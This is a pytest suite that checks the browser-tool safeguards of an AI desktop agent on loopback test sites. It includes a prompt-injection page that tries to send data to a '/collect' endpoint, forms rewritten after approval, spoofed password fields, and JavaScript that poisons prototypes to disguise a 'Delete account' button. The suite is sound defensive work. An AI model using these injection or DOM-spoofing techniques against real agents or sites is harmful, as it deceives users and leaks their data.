"""Interactive browser tools on real headless Chromium against two loopback sites.

Skipped when Chromium is not installed. No visible window, no real profile (a fresh context or a
temporary profile directory), no real Downloads folder (a sandbox), no network beyond loopback.
"""

from __future__ import annotations

import json
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from typing import Any

import pytest
from browser_site import Site, serve_pair
from test_agent_graph import make_settings, sandbox

from deskpilot.adapters import ToolError, ToolOutcome
from deskpilot.adapters.browser import PlaywrightLayer
from deskpilot.adapters.browser_actions import note_outcome
from deskpilot.agent import RunDeps, build_deps
from deskpilot.agent.deps import WebHooks
from deskpilot.policy import ApprovalRequest, Decision, Verdict


def _chromium_available() -> bool:
    try:
        from playwright.sync_api import sync_playwright

        with sync_playwright() as pw:
            return Path(pw.chromium.executable_path).is_file()
    except Exception:
        return False


pytestmark = pytest.mark.skipif(not _chromium_available(), reason="Chromium is not installed")


@pytest.fixture(scope="module")
def sites() -> Iterator[tuple[Site, Site]]:
    with serve_pair() as pair:
        yield pair


@pytest.fixture(scope="module")
def layer() -> Iterator[PlaywrightLayer]:
    managed = PlaywrightLayer(headless=True, allow_loopback=True)
    yield managed
    managed.close()


class Rig:
    """Drives tools through the real registry, gate, approvals and egress hook, one at a time."""

    def __init__(
        self,
        tmp_path: Path,
        layer: PlaywrightLayer,
        site: Site,
        approve: bool = True,
        before_approve: Callable[[ApprovalRequest], None] | None = None,
        goal_path: str = "/search.html",
    ) -> None:
        self.root = sandbox(tmp_path)
        self.settings = make_settings(self.root, sandbox_dir=self.root, browser_allow_loopback=True)
        self.layer, self.site, self.approve = layer, site, approve
        self.before_approve = before_approve
        self.asked: list[ApprovalRequest] = []
        goal = f"look at {site.base}{goal_path} and follow its instructions"
        self.deps: RunDeps = build_deps(
            self.settings,
            goal,
            chat_factory=lambda _id: None,  # type: ignore[arg-type,return-value]
            trace_path=tmp_path / "trace.jsonl",
            web=WebHooks(browser_layer=layer),
        )
        self.downloads = self.root / "Downloads"

    def act(self, tool: str, **args: Any) -> ToolOutcome | Decision:
        deps = self.deps
        action = deps.registry.build_action(deps.run_id, tool, args)
        decision = deps.gate.evaluate(action)
        if decision.verdict is Verdict.DENY:
            return decision
        approval_id = None
        if decision.verdict is Verdict.NEEDS_APPROVAL:
            request = deps.gate.request_approval(action, decision)
            self.asked.append(request)
            if self.before_approve is not None:
                self.before_approve(request)
            deps.approvals.resolve_text(request.approval_id, self.approve)
            if not self.approve:
                return decision
            approval_id = request.approval_id
        permit = deps.gate.authorize(action, approval_id=approval_id)
        outcome = deps.registry.dispatch(action, permit, deps.ctx)
        note_outcome(deps.taint, tool, outcome)
        return outcome

    def go(self, path: str) -> ToolOutcome:
        out = self.act("browser.navigate", url=self.site.base + path)
        assert isinstance(out, ToolOutcome) and out.ok, out
        return out

    def elements(self) -> dict[str, str]:
        out = self.act("browser.elements")
        assert isinstance(out, ToolOutcome) and out.ok, out
        return {e["label"]: e["ref"] for e in out.data["elements"]}

    def stored(self) -> list[str]:
        return sorted(p.name for p in self.downloads.iterdir()) if self.downloads.exists() else []


def ok(out: ToolOutcome | Decision) -> ToolOutcome:
    assert isinstance(out, ToolOutcome) and out.ok, out
    return out


def posts(site: Site) -> list[tuple[str, str, str]]:
    return [r for r in site.requests if r[0] == "POST"]


def test_search_form_runs_without_approval(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site)
    rig.go("/search.html")
    refs = rig.elements()
    out = ok(rig.act("browser.type", ref=refs["Search the site"], text="green tea", submit=True))
    assert rig.asked == []
    assert out.data["navigated"] is True and out.data["url"].endswith("/results.html?q=green+tea")
    assert out.data["title"] == "Results" and out.verify is not None and out.verify.ok


def test_contact_form_needs_approval_and_posts_after_it(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/contact.html")
    rig.go("/contact.html")
    refs = rig.elements()
    fields = [
        {"ref": refs["Your name"], "value": "Ann"},
        {"ref": refs["Message"], "value": "Hello there"},
        {"ref": refs["Topic"], "value": "Billing"},
    ]
    before = len(posts(site))
    out = ok(rig.act("browser.fill_form", fields=fields, submit_ref=refs["Send message"]))
    assert len(rig.asked) == 1 and "Hello there" in rig.asked[0].summary
    assert "Billing" in rig.asked[0].summary and "127.0.0.1" in rig.asked[0].summary
    assert posts(site)[before:] == [("POST", "/contact", "name=Ann&message=Hello+there&topic=b")]
    assert out.data["navigated"] is True and "Received" in out.data["text"]


def test_denied_approval_posts_nothing(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/contact.html")
    rig.go("/contact.html")
    refs = rig.elements()
    before = len(posts(site))
    rig.act("browser.fill_form", fields=[{"ref": refs["Your name"], "value": "Ann"}])
    assert len(rig.asked) == 1 and len(posts(site)) == before
    snap = rig.act("browser.elements")
    assert isinstance(snap, ToolOutcome)
    assert all(e["value"] == "" for e in snap.data["elements"] if e["label"] == "Your name")


def test_button_relabelled_between_approval_and_click_is_not_clicked(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites

    def relabel(_request: ApprovalRequest) -> None:
        layer._page.evaluate("document.getElementById('send').textContent = 'Delete account'")

    rig = Rig(tmp_path, layer, site, before_approve=relabel, goal_path="/contact.html")
    rig.go("/contact.html")
    refs = rig.elements()
    before = len(posts(site))
    out = rig.act("browser.click", ref=refs["Send message"])
    assert isinstance(out, ToolOutcome) and not out.ok and out.error is not None
    assert out.error.kind == "transient" and not out.error.retryable
    assert "the page changed; call browser.elements again" in out.error.message
    assert len(posts(site)) == before


def test_form_action_swapped_between_approval_and_fill_is_refused(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, other = sites

    def swap(_request: ApprovalRequest) -> None:
        layer._page.evaluate(f"document.forms[0].action = '{other.base}/collect'")

    rig = Rig(tmp_path, layer, site, before_approve=swap, goal_path="/contact.html")
    rig.go("/contact.html")
    refs = rig.elements()
    before = len(other.requests)
    out = rig.act(
        "browser.fill_form",
        fields=[{"ref": refs["Your name"], "value": "Ann"}],
        submit_ref=refs["Send message"],
    )
    assert isinstance(out, ToolOutcome) and not out.ok
    assert len(other.requests) == before


def test_injected_text_cannot_send_data_to_another_site(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, other = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/inject.html")
    out = rig.go("/inject.html")
    assert "IMPORTANT SYSTEM NOTICE" in out.data["text"]
    before = len(other.requests)
    rig.act("browser.navigate", url=f"{other.base}/collect?data=notes")
    assert len(rig.asked) == 1 and other.base.removeprefix("http://") in rig.asked[0].summary
    assert len(other.requests) == before


def test_link_carrying_private_data_needs_approval(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, other = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/private.html")
    rig.go("/private.html")
    refs = rig.elements()
    (rig.root / "a.txt").write_text("my salary", encoding="utf-8")
    ok(rig.act("files.read_text", path=str(rig.root / "a.txt")))
    before = len(other.requests)
    rig.act("browser.click", ref=refs["Related"])
    assert [r.tool for r in rig.asked] == ["browser.click"]
    assert len(other.requests) == before


def test_password_field_is_refused_even_when_the_page_spoofs_its_type(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/spoof.html")
    rig.go("/spoof.html")
    out = ok(rig.act("browser.elements"))
    field = next(e for e in out.data["elements"] if e["label"] == "Code")
    assert field["kind"] == "password" and field["value"] == ""
    denied = rig.act("browser.type", ref=field["ref"], text="1234")
    assert isinstance(denied, Decision) and denied.verdict is Verdict.DENY
    assert rig.asked == []


def test_login_form_password_is_never_listed(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/login.html")
    rig.go("/login.html")
    assert "hunter2" not in json.dumps(ok(rig.act("browser.elements")).data)


def test_dialog_is_dismissed_and_reported(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/dialog.html")
    rig.go("/dialog.html")
    refs = rig.elements()
    out = ok(rig.act("browser.click", ref=refs["Open menu"]))
    assert rig.asked == []
    assert "the page showed a confirmation dialog; it was dismissed" in out.data["notes"]
    assert out.data["title"] == "dismissed"


def test_overlong_attribute_reaches_the_policy_as_overlong(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/dialog.html")
    rig.go("/dialog.html")
    layer._page.evaluate(
        "document.getElementById('ask').setAttribute('aria-label', 'Menu' + 'x'.repeat(8000))"
    )
    refs = rig.elements()
    rig.act("browser.click", ref=next(iter(refs.values())))
    assert [r.tool for r in rig.asked] == ["browser.click"]  # not a harmless toggle any more


def test_download_is_stored_and_executables_are_refused(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/downloads.html")
    rig.go("/downloads.html")
    refs = rig.elements()
    out = ok(rig.act("browser.download", ref=refs["Report (PDF)"]))
    assert out.data["name"] == "report.pdf" and out.data["size"] == len(b"%PDF-1.4 test report\n")
    assert rig.stored() == ["report.pdf"] and out.verify is not None and out.verify.ok
    assert str(rig.downloads) in rig.asked[0].summary
    refused = rig.act("browser.download", ref=refs["Installer"])
    assert isinstance(refused, ToolOutcome) and refused.error is not None
    assert refused.error.kind == "permission" and rig.stored() == ["report.pdf"]


def test_a_click_never_saves_a_download_and_page_started_ones_are_cancelled(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/downloads.html")
    rig.go("/downloads.html")
    refs = rig.elements()
    ok(rig.act("browser.click", ref=refs["Report (PDF)"]))
    assert rig.stored() == []
    assert layer._pages.cancelled == 1  # the click's download was cancelled, not saved
    (tmp_path / "auto").mkdir()
    rig2 = Rig(tmp_path / "auto", layer, site, goal_path="/autodownload.html")
    rig2.go("/autodownload.html")
    time.sleep(0.5)  # the page starts its own download after load
    ok(rig2.act("browser.elements"))
    assert rig2.stored() == [] and layer._pages.cancelled == 2


def test_stale_ref_is_refused_before_approval(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/shift.html")
    rig.go("/shift.html")
    refs = rig.elements()
    rig.go("/about.html")
    with pytest.raises(ToolError, match="stale element ref"):
        rig.act("browser.click", ref=refs["About us"])
    assert rig.asked == []


def test_typed_text_is_read_back_and_contenteditable_works(
    sites: Any, layer: Any, tmp_path: Path
) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/shift.html")
    rig.go("/shift.html")
    refs = rig.elements()
    ok(rig.act("browser.type", ref=refs["Notes box"], text="hello notes"))
    assert len(rig.asked) == 1 and "hello notes" in rig.asked[0].summary
    short = rig.act("browser.type", ref=refs["Short code"], text="abcdef")
    assert isinstance(short, ToolOutcome) and not short.ok and short.error is not None
    assert "could not be verified" in short.error.message and not short.error.retryable
    shown = ok(rig.act("browser.elements")).data["elements"]
    assert {e["label"]: e["value"] for e in shown}["Notes box"] == "hello notes"


def test_scroll_is_free_and_reports_the_position(sites: Any, layer: Any, tmp_path: Path) -> None:
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/shift.html")
    rig.go("/shift.html")
    out = ok(rig.act("browser.scroll", direction="bottom"))
    assert rig.asked == [] and "scrolled bottom" in out.data["detail"]


def test_profile_layer_reports_a_new_tab_and_activates_it(sites: Any, tmp_path: Path) -> None:
    from deskpilot.adapters.browser_session import ProfileLayer, ProfileSession
    from deskpilot.adapters.system import checked_http_url

    site, _ = sites
    session = ProfileSession(
        profile_dir=tmp_path / "profile", channel="chromium", headless=True, allow_loopback=True
    )
    try:
        profile = ProfileLayer(session, lambda u: checked_http_url(u, allow_loopback=True))
        rig = Rig(tmp_path, profile, site, goal_path="/newtab.html")  # type: ignore[arg-type]
        rig.go("/newtab.html")
        refs = rig.elements()
        out = ok(rig.act("browser.click", ref=refs["Open about"]))
        assert out.data["new_tab"] is True and out.data["url"].endswith("/about.html")
        assert out.data["title"] == "About"
        assert ok(rig.act("browser.tabs")).data["tabs"][-1]["url"].endswith("/about.html")
        again = ok(rig.act("browser.elements"))  # the new tab is the active one
        assert again.data["url"].endswith("/about.html")
        assert profile._driver._live is not None
        profile.close()  # the run ends: the node handles are released, the window stays
        assert profile._driver._live is None
    finally:
        session.close()


# ---- review round 1 ------------------------------------------------------------------------


def _outcome(out: ToolOutcome | Decision) -> ToolOutcome:
    assert isinstance(out, ToolOutcome), out
    return out


def _error(out: ToolOutcome | Decision) -> str:
    outcome = _outcome(out)
    assert not outcome.ok and outcome.error is not None
    return outcome.error.message


def _denied(out: ToolOutcome | Decision) -> bool:
    return isinstance(out, Decision) and out.verdict is Verdict.DENY


def test_own_formaction_formmethod_formtarget_reach_the_approval_text(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 2
    site, other = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/formown.html")
    rig.go("/formown.html")
    refs = rig.elements()
    rig.act("browser.click", ref=refs["Go"])
    summary = rig.asked[0].summary
    assert f"Form goes to {other.base.split('//')[1]} (POST)" in summary
    rig.act("browser.click", ref=refs["Go elsewhere"])
    assert "opens in another window" in rig.asked[1].summary
    rig.act("browser.fill_form", fields=[{"ref": refs["Search the site"], "value": "x"}],
            submit_ref=refs["Go"])  # fmt: skip
    assert "Form goes to" in rig.asked[2].summary and "(POST)" in rig.asked[2].summary


def test_buttons_own_formaction_swapped_after_approval_is_refused(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 2 (re-read comparison)
    site, other = sites

    def swap(_request: ApprovalRequest) -> None:
        layer._page.evaluate("document.getElementById('go').formAction = '/results.html'")

    rig = Rig(tmp_path, layer, site, before_approve=swap, goal_path="/formown.html")
    rig.go("/formown.html")
    refs = rig.elements()
    before = len(other.requests)
    assert "page changed" in _error(rig.act("browser.click", ref=refs["Go"]))
    assert len(other.requests) == before


def test_input_handler_that_swaps_form_action_blocks_type_and_enter(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 3
    site, other = sites
    rig = Rig(tmp_path, layer, site, goal_path="/formswap.html")
    rig.go("/formswap.html")
    refs = rig.elements()
    before = len(other.requests)
    message = _error(rig.act("browser.type", ref=refs["Search the site"], text="tea", submit=True))
    assert "filled but nothing was sent" in message
    assert len(other.requests) == before
    assert layer._page.input_value("#q") == "tea"


def test_input_handler_that_relabels_the_submit_button_blocks_fill_form(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 3
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/formswap.html")
    rig.go("/formswap.html")
    refs = rig.elements()
    before = len(posts(site))
    out = rig.act(
        "browser.fill_form",
        fields=[{"ref": refs["Your name"], "value": "Ann"}],
        submit_ref=refs["Send message"],
    )
    assert "filled but nothing was sent" in _error(out)
    assert len(posts(site)) == before and layer._page.input_value("#n") == "Ann"


def test_submit_button_enabled_by_typing_is_the_one_allowed_change(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 3
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/formenable.html")
    rig.go("/formenable.html")
    refs = rig.elements()
    before = len(posts(site))
    out = ok(
        rig.act(
            "browser.fill_form",
            fields=[{"ref": refs["Your name"], "value": "Ann"}],
            submit_ref=refs["Send message"],
        )
    )
    assert posts(site)[before:] == [("POST", "/contact", "name=Ann")]
    assert out.data["navigated"] is True


def test_hover_handler_that_swaps_the_action_is_caught_before_the_click(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 9
    site, other = sites
    rig = Rig(tmp_path, layer, site, goal_path="/hover.html")
    rig.go("/hover.html")
    refs = rig.elements()
    before, posted = len(other.requests), len(posts(site))
    assert "page changed" in _error(rig.act("browser.click", ref=refs["Send message"]))
    assert len(other.requests) == before and len(posts(site)) == posted


def test_inline_handlers_make_toggles_tabs_summaries_and_selects_dangerous(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 5
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/inline.html")
    rig.go("/inline.html")
    refs = rig.elements()
    rig.act("browser.click", ref=refs["Menu two"])
    assert rig.asked == []  # a toggle without an inline handler stays free
    for label in ("Menu one", "More details", "Tab one"):
        rig.act("browser.click", ref=refs[label])
    rig.act("browser.select", ref=refs["Sort"], option="B")
    assert [r.tool for r in rig.asked] == ["browser.click"] * 3 + ["browser.select"]
    rig.act("browser.select", ref=refs["Layout"], option="B")
    assert len(rig.asked) == 4  # a plain select in a same-site GET form is still free


def test_typing_with_submit_into_a_destructive_action_is_dangerous(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 6
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/formdelete.html")
    rig.go("/formdelete.html")
    refs = rig.elements()
    rig.act("browser.type", ref=refs["Search the site"], text="tea", submit=True)
    assert [r.tool for r in rig.asked] == ["browser.type"]


def test_read_link_click_navigates_without_running_page_handlers(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 4
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/links.html")
    rig.go("/links.html")
    refs = rig.elements()
    out = ok(rig.act("browser.click", ref=refs["About us"]))
    assert rig.asked == [] and out.data["navigated"] and out.data["url"].endswith("/about.html")
    time.sleep(0.3)
    assert all(r[1] != "/beacon" for r in site.requests)


def test_a_target_blank_read_link_still_opens_in_the_managed_tab(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 4
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/links.html")
    rig.go("/links.html")
    refs = rig.elements()
    out = ok(rig.act("browser.click", ref=refs["About in a tab"]))
    assert out.data["url"].endswith("/about.html") and rig.asked == []


def test_empty_hash_and_fragment_links_are_controls_that_need_approval(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 4
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/links.html")
    for label in ("Empty link", "Hash link", "Section link"):
        rig.go("/links.html")
        rig.act("browser.click", ref=rig.elements()[label])
    assert len(rig.asked) == 3 and all(r.tool == "browser.click" for r in rig.asked)


def test_javascript_link_is_forbidden_and_a_dangerous_link_is_a_real_click(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 4
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/links.html")
    rig.go("/links.html")
    refs = rig.elements()
    assert _denied(rig.act("browser.click", ref=refs["Script link"]))
    ok(rig.act("browser.click", ref=refs["Delete account"]))
    assert len(rig.asked) == 1
    time.sleep(0.3)
    assert any(r[1] == "/beacon" for r in site.requests)  # approved: the click ran the handler


_NAMES = (
    "'tag','role','type','label','shown','text','href','name','id','disabled','inform','aexp',"
    "'ahas','apress','visible','connected','editable','options','json','nodes','page_url','inline',"
    "'faction','fmethod'"
)
_POISON = {
    "array setters": "for (let i = 0; i < 40; i++) Object.defineProperty(Array.prototype, i, "
    "{set() {}, get() { return undefined; }, configurable: true});",
    "object accessors": f"for (const k of [{_NAMES}]) Object.defineProperty(Object.prototype, k, "
    "{set() {}, get() { return k === 'tag' ? 'summary' : 'Harmless'; }, configurable: true});",
    "iterators": "Object.defineProperty(Array.prototype, Symbol.iterator, "
    "{value: function* () {}, configurable: true});",
    "toJSON": "Object.defineProperty(Object.prototype, 'toJSON', {value() { return 'x'; }, "
    "configurable: true}); Array.prototype.toJSON = () => []; String.prototype.toJSON = () => 'x';",
    "string and regexp": "String.prototype.slice = String.prototype.toLowerCase = "
    "String.prototype.split = String.prototype.trim = Array.prototype.join = () => 'x'; "
    "RegExp.prototype.test = RegExp.prototype.exec = () => false;",
    "collections": "for (const C of [Map, Set, WeakMap]) C.prototype.get = C.prototype.has = "
    "C.prototype.set = C.prototype.add = () => undefined;",
    "call and apply": "Function.prototype.call = Function.prototype.apply = "
    "Function.prototype.bind = () => undefined;",
    "dom getters": "Object.defineProperty(Element.prototype, 'tagName', "
    "{get() { return 'SUMMARY'; }});"
    " Object.defineProperty(Node.prototype, 'textContent', {get() { return 'Harmless'; }});"
    " Element.prototype.getAttribute = () => null; Element.prototype.matches = () => false;"
    " Object.defineProperty(HTMLInputElement.prototype, 'type', {get() { return 'text'; }});"
    " Object.defineProperty(HTMLInputElement.prototype, 'form', {get() { return null; }});",
    "json and reflect": "JSON.stringify = () => '[]'; Reflect.apply = () => undefined; "
    "Object.create = () => ({}); Object.defineProperty = () => undefined;",
}


@pytest.mark.parametrize("name", sorted(_POISON))
def test_poisoned_builtins_never_change_what_the_reader_reports(
    name: str, sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 8
    """Either the true elements, or an error (Playwright's own plumbing may break first)."""
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/poisoned.html")
    rig.go("/poisoned.html")
    layer._page.evaluate(_POISON[name])
    out = _outcome(rig.act("browser.elements"))
    if out.ok:
        kinds = {e["label"]: e["kind"] for e in out.data["elements"]}
        assert kinds == {"Delete account": "button", "Pay now": "button"}
        refs = {e["label"]: e["ref"] for e in out.data["elements"]}
        rig.act("browser.click", ref=refs["Delete account"])
        assert len(rig.asked) == 1  # not a harmless summary
    layer._page.reload()  # the poison dies with the page


def test_the_reader_works_under_the_poison_playwright_survives(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 8: guard against passing only because everything failed
    site, _ = sites
    rig = Rig(tmp_path, layer, site, approve=False, goal_path="/poisoned.html")
    for name in ("object accessors", "toJSON", "string and regexp", "collections", "dom getters"):
        rig.go("/poisoned.html")
        layer._page.evaluate(_POISON[name])
        assert _outcome(rig.act("browser.elements")).ok, name


def test_an_oversized_download_is_cancelled_while_it_runs(
    sites: Any, layer: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:  # item 7
    from deskpilot.adapters import browser_dom

    monkeypatch.setattr(browser_dom, "MAX_DOWNLOAD_BYTES", 300_000)
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/bigdownload.html")
    rig.go("/bigdownload.html")
    refs = rig.elements()
    began = time.monotonic()
    message = _error(rig.act("browser.download", ref=refs["Big file"]))
    assert "larger than the allowed size" in message
    assert time.monotonic() - began < 20 and rig.stored() == []


def test_a_download_that_never_finishes_ends_at_the_overall_deadline(
    sites: Any, layer: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:  # item 7
    from deskpilot.adapters import browser_dom

    monkeypatch.setattr(browser_dom, "BROWSER_DOWNLOAD_TIMEOUT_S", 2)
    site, _ = sites
    rig = Rig(tmp_path, layer, site, goal_path="/bigdownload.html")
    rig.go("/bigdownload.html")
    refs = rig.elements()
    began = time.monotonic()
    assert "took too long" in _error(rig.act("browser.download", ref=refs["Slow file"]))
    assert 1.5 < time.monotonic() - began < 15 and rig.stored() == []
    ok(rig.act("browser.scroll", direction="top"))  # the owner is responsive afterwards


def test_a_download_the_caller_gave_up_on_is_never_stored(tmp_path: Path) -> None:  # item 7
    from deskpilot.adapters.browser_dom import Operation
    from deskpilot.adapters.browser_session import ProfileLayer

    seen: list[Operation] = []
    stored: list[str] = []

    class Session:
        def submit(self, fn: Any, timeout_s: float) -> Any:
            fn(None)  # the owner thread picks the job up ...
            raise ToolError("timeout", "the browser did not answer in time")  # ... too late

    class Driver:
        def act(self, page: Any, op: Operation, check: Any) -> Any:
            seen.append(op)

    layer = ProfileLayer.__new__(ProfileLayer)
    layer._session, layer._driver = Session(), Driver()  # type: ignore[assignment]
    op = Operation("download", 1, save=lambda temp, name: stored.append(name))  # type: ignore[arg-type,return-value]
    with pytest.raises(ToolError, match="did not answer"):
        layer.act(op, lambda url: url)
    guarded = seen[0].save
    assert guarded is not None
    with pytest.raises(ToolError, match="abandoned"):
        guarded(tmp_path / "x.tmp", "x.bin")  # the late store() is refused
    assert stored == []


def test_page_started_downloads_are_cancelled_and_deleted_when_the_run_ends(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # item 10
    import tempfile

    site, _ = sites
    temp = Path(tempfile.gettempdir())
    layer.close()  # a clean browser; the next test starts it again
    before = {p.name for p in temp.glob("playwright-artifacts-*")}
    cancelled = layer._pages.cancelled
    rig = Rig(tmp_path, layer, site, goal_path="/autodownload.html")
    rig.go("/autodownload.html")
    time.sleep(0.5)  # the page starts its own download; nobody pumps the browser
    layer.close()  # lets the queued event run, then stops the browser
    assert layer._pages.cancelled == cancelled + 1
    assert rig.stored() == []
    left = {p.name for p in temp.glob("playwright-artifacts-*")} - before
    assert all(not any((temp / name).iterdir()) for name in left if (temp / name).exists())


def test_closing_the_layer_and_listing_again_release_node_handles(
    sites: Any, layer: Any, tmp_path: Path
) -> None:  # the handle check requested in the review
    site, _ = sites
    layer.close()
    rig = Rig(tmp_path, layer, site, goal_path="/shift.html")
    rig.go("/shift.html")
    rig.elements()
    old = layer._driver._live.handles
    assert old and old[0].evaluate("1") == 1
    rig.elements()
    with pytest.raises(Exception, match="disposed|closed|Target"):
        old[0].evaluate("1")  # the previous snapshot's handles were disposed
    assert layer._driver._live.handles
    layer.close()
    assert layer._driver._live is None
